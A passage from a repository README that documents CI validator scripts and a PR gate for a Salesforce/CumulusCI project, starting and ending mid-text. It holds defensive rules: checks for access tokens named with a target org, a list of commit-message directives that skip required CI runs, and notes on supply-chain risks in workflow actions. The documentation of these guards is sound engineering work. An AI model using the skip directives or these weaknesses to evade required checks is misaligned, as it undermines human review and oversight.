Exit 1 is at least one problem; exit 2 means that there are no rules to read. The `rule_quotes` pr_gate check
runs it. Tests: `tests/test_check_rule_quotes.py`.

### `check_skill_coverage.py`

Reports what an edit to a skill dropped. For each skill whose files differ from the merge base with
`--base`, in three parts:

- **Names**: identifiers in the skill's markdown at the base that are in none of its files now. They are
  the tokens in code spans and code blocks (tasks, commands, flags, objects, fields, paths), link targets
  and source tags with their dates. A name another skill gained in the same change counts as moved, not
  lost. One that another skill already had is lost here, with a note of where it is.
- **Text**: sentences, list items, table rows and code lines not found word for word. Rewording is
  legitimate, so this is a list to read: a count, or every piece with `--verbose`. Pieces of 12
  characters or fewer are not compared.
- **Files and routes**: files the skill no longer has; files under `references/`, `examples/` and
  `assets/` that `SKILL.md` led to at the base and does not now; and how many it describes with fewer
  words. `--verbose` lists those words, common ones included, when neither `SKILL.md` nor a `README.md`
  of the skill uses them anywhere now.

A sub-file keeps its name when it moves between folders of the skill. A renamed or deleted one is listed
as a file, not as a lost name; the script cannot tell the two apart. A citation that you point at another
file on purpose does show as a lost name.

It compares wording, not meaning. These show only in the text count and its `--verbose` list:

- a reworded sentence that now says the opposite;
- a deleted table row whose names are used elsewhere in the skill;
- a number that changed or went, such as a limit, whether or not its old value is still in another place;
- a name that left the rule that needed it and stays somewhere else;
- a name that stays only as a word in prose, such as `Status` in "Status is set".

A name is kept only as itself: `--org-name` does not stand in for `--org`. It does count as kept where it is
one part of a longer path, `Object.Field` or `task:option`, so losing `Status` while `Order.Status` stays
is not reported. A folder name with a trailing slash, `docs/more/`, is kept by any path below that folder.

A new skill has nothing to be compared with, so it is not examined.

```bash
python scripts/ai/check_skill_coverage.py --base origin/main                    # every changed skill; exit 0
python scripts/ai/check_skill_coverage.py --base origin/main --verbose <skill>  # with the text not found
python scripts/ai/check_skill_coverage.py --base <ref> --head <ref>             # two commits
python scripts/ai/check_skill_coverage.py --base origin/main --strict           # exit 1 when a name is lost
```

The `skill_coverage` pr_gate check runs it with the gate's own `--base` and shows its WARN lines: one for
each skill that lost a name, and one for each that lost a file. Neither fails the gate. The gate
passes `--notice`, so an unknown base or a crash of the comparison is a notice too: it says that the report
is incomplete, after the WARN lines of the skills already compared. A run with no base (`--all`,
`--changed-files-from`) says that nothing was compared. Only a script that cannot start
or that times out fails, as for every check. Run by hand without `--notice`, exit 2 is a tool error: a
ref git does not know, or a named skill that is not at the base, a new one included. Tests:
`tests/test_check_skill_coverage.py`.

### `check_skill_staleness.py`

Scans `skills/**/*.md` for release drift (the `skill_staleness` pr_gate check; selected by
changes under `skills/`, `docs/salesforce/` or `.claude/skill-manifest.yml`). Active release
is `salesforce_release_active` in `.claude/skill-manifest.yml`. Text is read per block (paragraph,
list item, table row, heading, or one fenced line), so wrapped labels and pins are read whole.
Rules: `snapshot-link` (a `docs/salesforce/<N>/...` path for an older N when the active snapshot
has the same file, same case), `stale-pin` ("Verified on Release <N>" with N older, unless the
block says it was not re-verified or also pins the active or a newer release, which exempts every
pin in the block) and `help-id` (a ``[Help: `ind.x`]`` id in no snapshot, or only in an older one
without that release number in the block; skipped for the older case when the active release has
no Help snapshot). Newer-release paths and ids are never flagged. `<!-- staleness: allow -->`
exempts matches touching its line; use it only for a deliberate older-release citation.

```bash
python scripts/ai/check_skill_staleness.py            # all skills; exit 1 on findings
python scripts/ai/check_skill_staleness.py FILE...    # these files only
```

Output is `path:line: rule: message`; exit 0 clean, 1 findings, 2 tool error. Tests:
`tests/test_check_skill_staleness.py`.

### `check_do_not_rules.py`

Fails on the items of AGENTS.md's **DO NOT — Safety Guards** list that a script can check
(todo 532). Each is checked as a state of the tree, not a pattern in the diff: no base ref is
needed, every gate mode runs it the same way, and a violation cannot sit in the tree because it
arrived some other way. Each finding names the file, the line where there is one, and the item's
AGENTS.md text.

| Item | Check | pr_gate check |
|---|---|---|
| 1 post_ux | `unpackaged/post_ux/` equals a fresh `ux_tool.py assemble` of `templates/`, except the manifest's `assembled_at`. A hand edit fails, and so does a template change committed without its regenerated output. | `post_ux_generated` (needs PyYAML; selected by `templates/`, `unpackaged/post_ux/`, `scripts/ux/`, `cumulusci.yml`) |
| 2 profiles | No `layoutAssignments` or `applicationVisibilities` in a `force-app/` profile. | `do_not_rules` (always runs) |
| 3 objects | No `actionOverrides` in a `force-app/` object file. | `do_not_rules` |
| 4 SFDMU | No object entry with `Insert` and `deleteOldData: true` unless its (plan, object) pair is in `APPROVED_INSERT_DELETE`. After the user approves one explicitly, add the pair there with the reason, so the approval is on the record. `tests/sfdmu/test_sfdmu_csv_expectation.py` reads the same list and refuses `deleteOldData` on any operation. | `do_not_rules` |
| 5 access token | No `.py` or `.sh` line (comments aside) naming an access token together with a target org. `tests/` is not scanned. | `do_not_rules` |
| 6 flexipages | No `<type>EmailTemplatePage</type>` under `templates/flexipages/`. | `do_not_rules` |
| 7 network email | No email in an `rlm.network-meta.xml` but the placeholder `rlm-network-sender@example.com`. | `do_not_rules` |

Review-only, with the reason:

- **8 (no commit or push to `main`, `preview/*`, `release/*`)**: a push is not in any diff or tree.
  Branch protection and the required `Mechanical checks` status enforce it.
- **9 (Robot dryrun is not verification)**: whether a Robot or `tasks/rlm_*.py` change is
  behavioral, and whether a live run happened, is judgement and org state. The
  `blocked: needs-live-verification` label is a PR fact the gate cannot read.

Every rule had no finding on main and on each of the last 50 merged PRs' trees when it was added.

```bash
python scripts/ai/check_do_not_rules.py             # items 2-7; exit 1 on findings
python scripts/ai/check_do_not_rules.py --post-ux   # item 1 (runs the assembler)
```

Exit 0 clean, 1 findings, 2 tool error. Tests: `tests/test_pr_gate.py`.

### `check_helper_imports.py`

The modules directly under `scripts/` (`sf_errors`, `soql_literal`, `sf_token`, `_output_root` and
the rest) are imported by their plain name, with `scripts/` on `sys.path`, everywhere: scripts, CCI
tasks, the harnesses and tests. Python treats `scripts.sf_token` and `sf_token` as two modules,
each with its own `SfTokenError`, so in a process that loads both (CumulusCI runs every task in
one) an `except` misses the error the other copy raises.

It reads every `.py` file Git tracks or would add and fails on these package forms:
`import scripts.<name>`, `from scripts import <name>`, `from scripts.<name> import ...`, the relative
import that means the same module, and a string that is exactly such a name (a `mock.patch` target).
No file is exempt, and the names come from the tree, so a new module is covered from the start.
Packages in a folder (`scripts.build_stamp`) are not affected.

It does not see `import scripts` followed by `scripts.<name>.x`, `from scripts import *`, a name built
at run time (an f-string or a concatenation), `importlib.import_module(".<name>", "scripts")`, or code
inside a string (`python -c`). No file did any of these when the check was added.

A script inside a skill uses the same plain name, with its copies in `_shared/` on `sys.path` and not
`scripts/` (`sync_skill_copies.py`, below).

```bash
python scripts/ai/check_helper_imports.py
```

Output is `path:line: what to import instead` (no line for a file it cannot read); exit 0 clean,
1 findings, 2 tool error. It is the `helper_imports` pr_gate check, which always runs. Tests:
`tests/test_check_helper_imports.py`.

### `sync_skill_copies.py`

A skill can be installed without the rest of the repository, so a script in `skills/<skill>/scripts/`
imports generated copies from `skills/<skill>/scripts/_shared/` and not the modules under `scripts/`.
This writes those copies. It reads the imports of each skill's scripts, follows a helper that needs
another helper, and copies exactly those. `PACKAGES` in the script lists the installed packages that a
skill's scripts may import.

`LISTED` names the few files that a skill gets although no script of it imports them: a tool whose command the
skill's text gives, and the data the tool reads. Such a tool stays where it is, imports the standard library only,
and meets the script contract. Its data is copied byte for byte.

Never edit a copy. Change the source, run the script and commit both:

```bash
python scripts/ai/sync_skill_copies.py            # write
python scripts/ai/sync_skill_copies.py --check    # compare only; exit 1 on a difference
```

Each copy that is missing, differs or is no longer needed is one line of output. Exit 0 when the copies
match or were written, 1 when `--check` finds a difference or a file is left for you to remove, 2 when it
cannot run, as on a Python older than 3.10. A refusal writes nothing. If the operating system refuses a
read or a write, the exit is also 2, and copies written before it stay. The script's docstring says which
imports it does not see, such as relative ones, and has the full list of what stops the run. The list of
standard library modules is that of the Python that runs it; CI runs 3.13.

A script directly under a skill's `scripts/` needs two lines to find its helpers, and imports them without leaving bytecode;
the [script contract](../../skills/skill-authoring/references/structure.md#the-script-contract) has the lines.
This tool does not check that they are there: `check_script_contract.py`, below, does.

Those you are most likely to meet, each with exit code 2 and a message that names the file. They fail the
gate too:

- An import that a skill installed alone would not have.
- An import of a helper that has the name of a standard library module or of a package in `PACKAGES`.
- A Python file in `_shared/` without the generated line, where a copy belongs. A data file has no such line, so one
  that stands where a listed data file belongs is overwritten.
- A path in `LISTED` that is not a plain path to a regular file, or a listed tool that imports more than the standard
  library or has a name that is taken.
- A symbolic link directly in `skills/` or anywhere under a skill's `scripts/` folder. An untracked one in
  your working checkout counts too, such as those in a virtual environment.

A copy that still has the generated line at its top is replaced or deleted even if somebody edited it. To
take one over as the skill's own module:

1. Save your version in the skill's `scripts/` under a new name, without the generated line.
2. Import it by that name.
3. Run the script. It deletes the copy if nothing imports it any more.

It is the `skill_copies` pr_gate check, selected by `scripts/`, `skills/` and `docs/erds/`. Tests:
`tests/test_sync_skill_copies.py`.

### `check_script_contract.py`

The lint of the scripts inside skill folders. The contract, with what a reviewer has to check, is in
[skill-authoring](../../skills/skill-authoring/references/structure.md#the-script-contract); the script's
docstring lists each rule and what it does not see. It reads the source and runs nothing.

```bash
python scripts/ai/check_script_contract.py
```

Each finding is one line, `file: rule: what to do`. The last line says how many skills it read, and that tools
under the top-level `scripts/` are not checked, with one exception: `org-named`, the rule that
a person names the org on every run, covers every Python file there too. Exit 0 when clean, 1 on any finding, 2 when it cannot run.

It is the `script_contract` pr_gate check, selected by `scripts/` and `skills/`. Tests:
`tests/test_check_script_contract.py`. They also start every script directly in a skill's `scripts/`, and each listed tool in `_shared/`, in a copy with
a fake `sf` and the network blocked, for two rows of the contract: a start leaves the skill as it was, and a script for one org
refuses a second.

### `check_mirror_safety.py`

Every tracked file is published to a public mirror, so none may cite an internal source: the
claim stays, the source name goes (skill-authoring -> Source tags and open items). One rule per
shape of citation, each specific enough to stay quiet on public and repo-local text:

| Rule | Fails on |
|---|---|
| `repo` | a `p4/` depot path, a `2NN-patch` or `2NN patch branch`, `core/<module>/java/` or `/apex/`, `core/<x>-udd/` | <!-- mirror-safety: allow -->
| `java` | `Name.java`, `.java:<line>` | <!-- mirror-safety: allow -->
| `gus` | a GUS work item id (`W-` and six or more digits) |
| `gate` | `SOME_NAME_GATER`, `@PermGuard` | <!-- mirror-safety: allow -->
| `label` | a core label-file citation: `.xml:<line>` under shared-labels, i18n or labels, or `industries-*.xml:<line>` |
| `chat` | a `slack.com/archives/` link | <!-- mirror-safety: allow -->
| `denylist` | internal repository and tool names, matched from a private denylist (below) |
| `tag` | a `[Platform behaviour, traced: ...]` parameter that names a source (the word core, a backticked class named for a role such as `...Impl` or `...Validator`, a `.java` file, a `p4/` path or `2NN-patch` branch), after a colon, semicolon or comma, also in a combined or line-wrapped tag |
| `entity` | an entity-definition file citation, `Name.entity.xml` | <!-- mirror-safety: allow -->
| `core` | the retired `[Core]`, `[Core: ...]` (and `[core: ...]`; a lowercase `[core, ...]` list, as in `tags: [infra, core]`, and a bare `[core]` is a git config section and passes) and list forms such as `[Help, Core]`, a bare `[GUS]` tag, and the terms `core source`, `core UDD`, `core trace`, `core defines/does/sets`, `core engineer`, `core code`, `per core`, `core 2NN` and `core-traced` | <!-- mirror-safety: allow -->

The `denylist` rule reads one case-insensitive regex per line (`#` comments and blank lines
ignored) from the file named by `MIRROR_SAFETY_DENYLIST`, else from
`.agents/artifacts/tools/mirror-safety-denylist.txt` in the maintainer's artifacts checkout.
With no file the structural rules run alone, one line on stderr says the private denylist was
not loaded and the verdict reads `clean (structural rules only; ...)`; that is not a failure. CI and any clone without the artifacts checkout therefore run
the structural rules only, so the maintainer runs the check with the denylist before each push.

The bare `[Platform behaviour, traced]` tag, a parameter that qualifies the behaviour, and
public names (sObjects, fields, Connect resources) pass. Not machine-checked, so a reviewer's call: Quip and
Confluence links, GUS record links and people's names.
A line that must keep a match carries `mirror-safety: allow`, which exempts that line only (for a
tag wrapped over lines, the line that names the source). The Help, developer-guide and
release-note captures under `docs/salesforce/<n>/` are public text and are not scanned; the
checker and its test hold the patterns as fixtures, so only the private denylist reads them. The
gate runs it as the always-run `mirror_safety` check over every tracked and untracked (not
ignored) text file (about 16 seconds, measured 2026-12-19), reading each file as it is in the working tree and,
where that differs, as it is staged. A non-UTF-8 byte does not hide a file, a UTF-16 file is
decoded, and a file with a NUL byte near its start is skipped only when its extension is not one
the repo keeps as text; a file named on the command line that cannot be read as text is an
error. Each rule and the denylist also read the text with line breaks joined, so a phrase
soft-wrapped over two lines is caught (on its first line; an allow marker does not exempt it).
`--base REF` scans every file that differs from the merge base, in the working tree or the
index, plus untracked files, each whole, and reports every finding in them, old lines included:
there is no added-line filter. Rename and copy detection is off, so a renamed or copied file is
listed by its new path. Neither mode reads
commit history. Known limits (the module docstring lists them): `--skip-worktree` and
`--assume-unchanged` entries, commit history, an empty `MIRROR_SAFETY_DENYLIST=` value, UTF-16
without a byte-order mark, and a file with a NUL byte whose extension is not in the text list. When the private
denylist is not loaded the gate still passes, and prints the notice under the check's name.

```bash
python scripts/ai/check_mirror_safety.py              # every tracked text file
python scripts/ai/check_mirror_safety.py --base origin/main   # only the files this branch changed
python scripts/ai/check_mirror_safety.py FILE...      # these files only
```

Output is `path:line: rule: text`; exit 0 clean, 1 findings, 2 tool error. Tests:
`tests/test_check_mirror_safety.py`.

### `check_docs_entry_paths.py`

Keeps three things from drifting back after the docs were reordered around the reader who was
handed an org (the `docs_entry_paths` pr_gate check, which always runs):

1. Every guide directly under `docs/guides/` is linked from `docs/index.md`. Pages in a
   subfolder, such as the workshop's, are reached from their own README and are not required.
2. The retired name of Salesforce's hosted MCP product appears only in the files on
   `RETIRED_NAME_ALLOWED`: the skill sub-file that records the retirement, and the checker and
   its test, which hold the pattern. Every tracked UTF-8 file is read, a line at a time,
   except the frozen snapshots under `docs/salesforce/`. The server's API name, written with a hyphen, is not
   the product name and passes.
3. A `git clone` command appears in Markdown only in the files on `CLONE_ALLOWED`: the install
   guide, the local-installation guide, `CONTRIBUTING.md`, the tracker skill (which clones
   another repository) and the workshop's Docker page. A command is `git clone` at the start of
   a line or of a code span, followed by an option, a `<placeholder>`, a URL or a path ending in
   `.git`; a sentence that mentions a clone passes, wherever it wraps.

A path on either list that git no longer tracks is reported, so the lists shrink with the
tree. To allow a new place, add the path to the list with the reason beside it. If a rule
starts drawing edge cases, simplify it.

```bash
python scripts/ai/check_docs_entry_paths.py [--root <repo>]
```

Output is one line a problem (`path[:line]: what is wrong and where to point instead`); exit 0
clean, 1 problems, 2 when git cannot list the tree. Tested by
`tests/test_check_docs_entry_paths.py`, which builds throwaway repositories and reads no
repository file. The link and anchor check in `analyze_agent_tooling.py` also covers
`docs/index.md` and `docs/guides/workshop/README.md`.

### `pr_gate.py`

Runs the mechanical checks a change actually needs, and reports the status of **every**
check — including the ones it skipped, and why. One command instead of remembering which
of sixty-four validators a given diff should have run.

```bash
python scripts/ai/pr_gate.py --base origin/main   # select from the diff vs a base ref
python scripts/ai/pr_gate.py --all               # run everything
python scripts/ai/pr_gate.py --list              # the matrix: check, gating, deps, triggers
python scripts/ai/pr_gate.py --requirements --base origin/main   # pip deps the selection needs
python scripts/ai/pr_gate.py --requirements --stage 1 --base origin/main   # one install stage (CumulusCI first, Robot stack second)
python scripts/ai/pr_gate.py --needs-node --base origin/main     # true when a selected check needs npm packages
```

Any `python` can start it. When that interpreter lacks a selected check's dependency, the
gate re-runs itself under the **gate interpreter**, the main checkout's `.venv` (also from a
worktree), which `gate_python.py` resolves and probes. It prints a `note:` line saying so. If
the gate interpreter is missing or incomplete, the note says why and the run continues, so
`MISSING-DEP` reports what's absent. CI installs the selection's requirements into its own
interpreter, so it never re-runs. Node is the exception to the re-run: the gate interpreter
can't supply it, so a missing Node or `node_modules` (the `lwc_jest` check) goes straight to
`MISSING-DEP`. CI sets up Node from `.nvmrc` and runs `npm ci --ignore-scripts` when
`--needs-node` prints `true`. Setup: [local-installation.md, Step 6](../../docs/guides/local-installation.md#step-6--create-and-activate-a-virtual-environment-venv).

Selection lives here rather than in a workflow's `paths:` filter because the two ways of not
running fail in opposite directions. A workflow skipped by path filtering reports nothing, so a
check required on it stays **Pending** and blocks the merge indefinitely; a job or step skipped
by an `if:` condition reports **success**, so it reads like a pass. (This paragraph said the
first behaved like the second until round 12 of review; the conclusion held, the reason did
not.) The same care drives four statuses that are easy to conflate:

| status | meaning | fails? |
|--------|---------|--------|
| `SKIPPED` | not selected — nothing it covers changed | no, and it says so on its own line |
| `MISSING-DEP` | selected, but a package, the interpreter floor, Node or `node_modules` is absent | **yes** — otherwise a broken install silently turns a gate green |
| `ADVISORY` | runs and reports, never fails | no, and the reason is printed inline |
| `ADVISORY-DEP` | advisory, and its dependency is absent too | no — an advisory check cannot fail for a missing dep either |

No check is currently advisory. `validate_sfdmu_v5_datasets.py` (`sfdmu_datasets`) was the one
exception, exiting non-zero on a clean tree because of two false-positive Criticals plus High
findings under the unwired `mfg/en-US/mfg-multicurrency` plan (counted below). Pack 123 fixed the
Criticals — a
`Readonly` object is queried from the target org and owes no source CSV, and a per-pass object's CSV
can live at `objectset_source/object-set-N/<Object>.csv`, an *alternative* to the root CSV **for that
pass only** — and only when the plan's top-level `useSeparatedCSVFiles` is `true`; pass 1 always reads
the root regardless of the flag. Neither qualifier met, the root CSV is still owed. Both gates stay
conditional on their own reason, so an `Upsert` object with no CSV anywhere still fails;
`tests/sfdmu/test_sfdmu_csv_expectation.py` pins both directions in 251 cases. Two mechanisms make that
pinning necessary rather than decorative. `_parse_object_configs` keeps only the *first* declaration,
so reading the operation from the merged config would let a `Readonly` first pass silence a writable
later pass. And the exemption has to be keyed on the **pass**, not the object: `BillingPolicy` in
`qb-billing` is `Upsert` in pass 1 and `Update` in pass 4 with an override only for pass 4, so a
name-keyed exemption stops checking the root CSV that pass 1 reads — 16 objects across 7 scanned plans
have that shape (11 in the 5 that `cumulusci.yml` wires), against exactly one of the 17 objects
carrying an override (`procedure-plans/ProcedurePlanOption`) declared in a single pass. Repo-wide 399
objects are single-pass, so the comparison only holds among the objects a name-keyed gate would exempt.
**High** findings were left standing after that fix — zero-byte `Upsert` CSVs under
`datasets/sfdmu/mfg/en-US/mfg-multicurrency/`, which loaded nothing. Those were real, but dormant, and
the reason was broader than that one plan: `grep -ic mfg cumulusci.yml` returned **0**, so all twelve
`mfg` plans were unwired — this one was not singled out. Pack 110 deleted it rather than adding
header rows, following `q3-multicurrency`, which was deleted in `dab545ab` carrying zero-byte
`CostBook`/`CostBookEntry` CSVs of its own — the identical finding, disposed of by removing the plan.
*Either* severity bucket had failed the validator, which is why landing 123 alone did not turn this
check green — it took 110 too (pack 123, pack 110 — "pack N" throughout this file means an entry in
the durable todo tracker under `.agents/artifacts/todos/`, which is gitignored, so the reference
resolves for whoever holds that tree and not from a fresh clone; likewise "round N" means a round of
review on the pull request that added this workflow). With both landed, the live tree is 0 Critical,
0 High, and `sfdmu_datasets` now gates like every other check. The mechanism itself remains available:
a check that always fails gets ignored, and
an ignored check is worse than an absent one, so any future case gets labelled with its reason instead
of being dropped or allowed to fail every matching PR.

Three details worth knowing before editing the matrix.

`unlisted_suites()` fails the gate when a suite under `tests/` is not claimed by any check —
a new suite that nothing runs is not a passing suite. It walks the tree recursively and
counts `.sh` as well as `.py`, because the first version listed only the top directory and
so reported "none unclaimed" while 30 nested suites and 2 shell scripts went unrun. A suite
that genuinely should not run in CI goes in `EXCLUDED_SUITES` with its reason, so the
exclusion is a written decision rather than an oversight. A directory claim covers only the
`.py` files beneath it, since the checks that claim directories invoke pytest: a shell suite
added under `tests/build_harness/` stays unlisted until someone runs it or records why not.

Three pytest-style suites under `tests/` had no `__main__` (`skills/document-generation/test_docgen_helpers.py`,
`metadata/test_billing_portal_config.py`, `cci_tasks/test_create_invoice_schedulers.py`). Run as
`python tests/<path>`, they used to exit **0 having run nothing**, because nothing at module
level calls their tests. Each now ends with a `__main__` that
hands the file to `pytest.main`, so a direct run runs them (and fails with `ImportError` where
pytest is missing). The gate still invokes them through pytest.

A check has to be selected by **every file it reads**, not only by the code it tests — the
absence hole one level up from a missing check. Five shipped at once: a suite asserting that
this README cites its current size while a README edit selected nothing; the CumulusCI pin
compared against `prepare-rlm-org.yml` with that workflow untriggered; the "do not edit"
generated references editable without the drift check running; the manifest audit resolving
paths repo-wide from a three-prefix trigger list; and two suites reading a skill's stated count
and a `docs/references/` example outside their triggers. Each was invisible the same way — the
check ran and passed, just not when the input it asserts against changed. `tests/test_pr_gate.py`
now enumerates the paths each suite names and fails if any of them cannot select that suite;
the two script-backed checks get exact gates instead, reading `_PATH_ROOTS`/`_ROOT_FILES` out
of `skill_manifest.py` and the required-file lists out of `analyze_agent_tooling.py`, so a
hand-kept copy cannot drift. Writing that enumeration immediately found three more: `CLAUDE.md`
is a file `analyze_agent_tooling.py` asserts the presence of, the `qb-dro` dataset is read by
`test_fulfillment_scope_tolerance.py` to verify a banner's count, and the gate's own suite reads
two other `scripts/ai/` modules to prove the matrix still selects on their constants.

That enumeration then had to be widened twice, because a guarantee is only as wide as the
shapes it recognises and a shape it cannot see fails nothing. It skipped **directory**
arguments, so the ~30 suites under `tests/build_harness/` and `tests/txn_data_harness/` — named
only by their parent directory — sat outside it entirely; and it required a slash to recognise a
path, so a root-level file named as a single segment (`repo_root / "tui-cci"`) was invisible.
Together those hid a real gap: `tests/build_harness/test_tui_launcher.py` copies and executes
the root `tui-cci` launcher, which **no** matrix entry selected, so a launcher regression could
merge with its own existing test unrun. A single rooted segment now counts when it names a root
*file* — `os.path.join(REPO, "scripts")` is a directory on its way to a longer path, not a read
— and only the outermost node of a `REPO / "a" / "b"` chain counts, since `ast.walk` sees every
prefix in it and each one is a validly rooted path.

The rule runs the other way too: a check must be selected by the script it **executes**. The
enumeration above walks each check's test-suite sources, so the two checks whose command is a
validator rather than a suite contributed nothing to it — and both were editable without the
check that runs them running, leaving only `agent_tooling`'s syntax scan between a semantic
regression in a validator and a merge. Derived from each check's own `cmd` rather than a
hand-kept list, with a positive control: on a correct matrix, blinding that rule yields the same
empty answer, so the assertion alone cannot tell a held property from an unexercised one.

The meta-check that carries all of this is selected by any `tests/` change, not just by edits to
itself. Otherwise a PR could add a repo-file read to some other suite, omit the trigger, and the
one check that would have caught the omission never ran. That widening makes the suite selectable
by its own fixtures, so `main_with()` refuses a fixture whose paths would select the gate — once,
centrally, rather than trusting every future call site. Worth knowing if you remove that guard:
the failure mode is not a failing check but a **hang**, each level re-running the gate inside the
level above it, bounded only by the nested per-check timeouts.

A dependency is probed by really importing it, in a child process, not by `find_spec`. The
distinction is not academic: CumulusCI 4.8.1 imported `fs`, which imported `pkg_resources`,
which a Python 3.12+ venv does not have until setuptools is installed — so `find_spec` called
that install fine, and the breakage surfaced later as unrelated-looking suite failures.
(CumulusCI 4.10.1 dropped `fs`; the pinned 4.11.0 does not use it either.) The
`cumulusci` entry therefore probes `cumulusci.core.tasks`, the depth a task actually needs,
and `--requirements` emits `setuptools>=75.4` ahead of the CumulusCI pin whenever a
selected check needs it — the same pin `prepare-rlm-org.yml` installs. Emitting it is the
point: installing exactly what `--requirements` prints has to *work*, or the caller gets
`MISSING-DEP` for a dependency it just installed and has to rediscover why.

Selection diffs `base...HEAD` — three dots, from the merge base — so commits that landed on
the base after the branch diverged do not enlarge it, and uncommitted work counts too, so
running it before a commit is honest. That last part needs `--untracked-files=all`: plain
`git status --porcelain` collapses a wholly new directory to a single `?? docs/` entry — the
topmost new directory, not even the leaf — so every file in a new subtree was invisible to
suffix and deeper-prefix triggers while the report still said uncommitted work was covered.
Exit 0 all selected gating checks passed, 1 at least
one failed, 2 usage or tool error (matching `check_branch_scope.py`, so a tool error is
never read as a verdict). That contract is only worth having if it holds everywhere, and it took
three rounds to make it: the CCI-reference check returned 1 when its `git status` failed,
presenting an unusable git as a failed check while the two calls in `changed_files()` already
died; then a command that could not be spawned at all raised `OSError` out of `run()` and escaped
as a traceback, which the interpreter turns into exit 1; then the *same* spawn gap turned out to
remain at every call site that bypasses `run()` — `changed_files()` caught only
`FileNotFoundError`, so a git present on `PATH` but not executable (`PermissionError`, equally an
`OSError`) still escaped, and the drift check's status call had no spawn guard at all.

Adding a guard per call site is what failed twice, so git now has one door: **`git(args,
purpose)`** dies on a spawn failure and on a non-zero exit, and a test refuses a raw
`subprocess.run` in any function other than the three that own a guard. The one exception is
`fatal=False`, which returns `None` on either failure instead. It exists for the config guard,
which fails a changed config closed (with its diff) when git cannot read a snapshot or list the
local branches. `None` is never mistaken for an empty answer. A **timeout** deliberately
stays a check failure: a check that hangs is a property of the change under test, unlike an
interpreter that will not start.

What it deliberately does not cover: `check_branch_scope.py --pr <n>` and
`check_commit_signatures.py --pr <n>` themselves. The matrix runs those checkers' *tests*, which
is a path-selectable thing, but each per-PR verdict takes a PR number and talks to GitHub, so it
belongs in the workflow (which has `github.event.pull_request.number`) rather than in a local,
hermetic gate. A local run prints a line saying so.

That workflow is `.github/workflows/pr-checks.yml`, and it runs on every pull request: it asks
`--requirements` what the selection needs, installs exactly that, runs the gate, then runs the
per-PR branch scope and the commit-signature check. `Mechanical checks` **is** a required status check, on `main`, `preview/*` and `release/*`, pinned to the GitHub Actions app so no other actor can report a same-named check to
satisfy it. That was a separate act from writing the workflow — repository settings, not a file here —
and until it happened every guard below was advice.

Four platform behaviours sit outside every guard in that file and are worth knowing before
trusting a green:

* **`[skip ci]` skips the whole thing.** A head commit whose message contains `[skip ci]`,
  `[ci skip]`, `[no ci]`, `[skip actions]`, `[actions skip]`, or a `skip-checks: true` trailer
  produces no run at
  all. That *was* a complete, self-service bypass needing no permissions. Now that the check is
  required the identical case leaves it **Pending**, which blocks — same mechanism, opposite sign,
  and the clearest illustration of why requiring the check was the load-bearing step rather than a
  formality. **Demonstrated the hard way:** the commit that made the check required had one of those
  strings in its message *because it was describing this bullet*, and GitHub skipped every workflow
  on it — zero runs, no check run on the head SHA, and the PR correctly unmergeable with no merge
  conflict. So the trap is not only a bypass an author might reach for deliberately: **a commit
  message that quotes a skip directive triggers it**, and the commits most likely to quote one are
  the commits that edit this file. Refer to the directives by name in commit messages, never in
  their bracketed form. File contents are unaffected — the scan reads commit messages only, which
  is why the bracketed list above is safe to keep here.
* **The two actions are pinned to full commit SHAs.** `actions/checkout` and `actions/setup-python`
  run in the workspace immediately before the gate, so a repointed tag could patch the scripts or
  shim `python`, which is precisely the class the shell rules spend two hundred checks refusing.
  Both are pinned to a commit SHA with a `# vX.Y.Z` comment, as the ESAG GitHub Actions Security
  Guide requires, and Dependabot (`.github/dependabot.yml`) proposes updates to the pins. The
  suite accepts only a full 40-hex SHA here. Repo-wide, `tests/repo/test_workflow_policy.py` (in
  `yaml_offline_suites`, selected by any change under `.github/workflows/` or `.github/actions/`)
  reads the parsed YAML of every workflow and local action and enforces the ESAG guide's rules:
  every `uses` pinned to a full SHA; actions only from allowed owners; least-privilege top-level
  and job-level `permissions`; no `${{ }}` interpolated into a script; and no attacker-controlled
  event value in an action input. So a tag can't come back even while the repository's
  "require full-length commit SHA" setting is off. (The first version of the rule compared the whole `uses:` string
  against `@v6` and refused the *stronger* pin; the second accepted a tag or a SHA.)
  What remains is accepted rather than solved: a compromise of the pinned commit itself. The job
  holds `contents: read` plus `pull-requests: read` and no repository secrets, so its only
  credential is the read-scoped `GITHUB_TOKEN`, which is not nothing but cannot write. Also note
  `setup-python` legitimately prepends to `PATH`, which is the same class the `$GITHUB_PATH` rule
  forbids in a `run:` line — permitted only because it arrives through `uses:`.
* **`merge_group` runs are not equivalent to a PR run.** A merge-queue run has no base ref, so it
  selects `--all` and skips the branch-scope and commit-signature steps: FOREIGN/STACKED and
  unverified commits are not checked there. It is wired
  anyway because a required check that never runs in a merge queue deadlocks the queue, and the
  triggers are now whitelisted (`pull_request` and `merge_group`, nothing else) by a check.
* **`workflow_dispatch` was removed, and the reason generalises.** A manual run publishes a check
  with the *same name* on the same SHA, and GitHub shows the latest conclusion for a name — so a
  dispatch on a PR's head SHA does not sit beside the PR's verdict, it *replaces* it. Anyone with
  write access could publish that check with no commit and no review. It could not turn a *failing*
  gate green — a dispatch selects `--all`, a superset of any `--base` selection, so whatever failed
  fails again — but it skips the branch-scope and commit-signature steps, which are gated on
  `pull_request`, so a FOREIGN or STACKED finding, an unverified commit, or a persistent tool error
  there is cleared by one button. Convenience for
  re-running a check does not buy that. The same argument rules out `push` and any other event that can carry a
  PR head SHA, which is why the trigger list is a whitelist rather than a blacklist.

The suite asserts the workflow cannot be quietly defanged, because every way of disabling it
leaves a green PR behind — the same absence the gate exists to close, one level up. Load-bearing
rather than stylistic: no `paths:` filter (a path-skipped workflow leaves a required check
Pending, blocking every PR that misses the paths; it is an `if:` skip that reports success),
`fetch-depth: 0` (past a shallow boundary `git diff base...HEAD` fails outright, and the gate
turns a failed git into exit 2 — a tool error, not a pass; the pin buys a *usable* diff rather
than protection from a silent empty one), an *executed* invocation that is not `--requirements` (that one resolves
dependencies; its exit code is not a verdict), `--pr` on the branch-scope call (without it the
checker silently loses its STACKED signal), a Python floor **derived from the matrix's highest
`min_python`** rather than written down (a check below its floor reports `MISSING-DEP`, which
fails the gate — so a runner that satisfied a hardcoded 3.10 would have failed the job it was
meant to protect), and no `${{ }}` anywhere the shell can see it. Dependencies are never
restated: an install line may name `${reqs}` or upgrade pip and nothing else, a rule that needs
no package list and so cannot drift from `PINS`/`CO_REQUIRES`/`deps`.

Two properties of *how* those assertions are written, both learned by having them fail:
every one reads the **comment-stripped** body, because a rule about what the job does must not
be satisfiable by prose about what it does; and each is paired with a positive control feeding
it the violation, because on a correct file a working rule and a blind one return the same
answer. This file is densely commented precisely because each setting matters, which is what
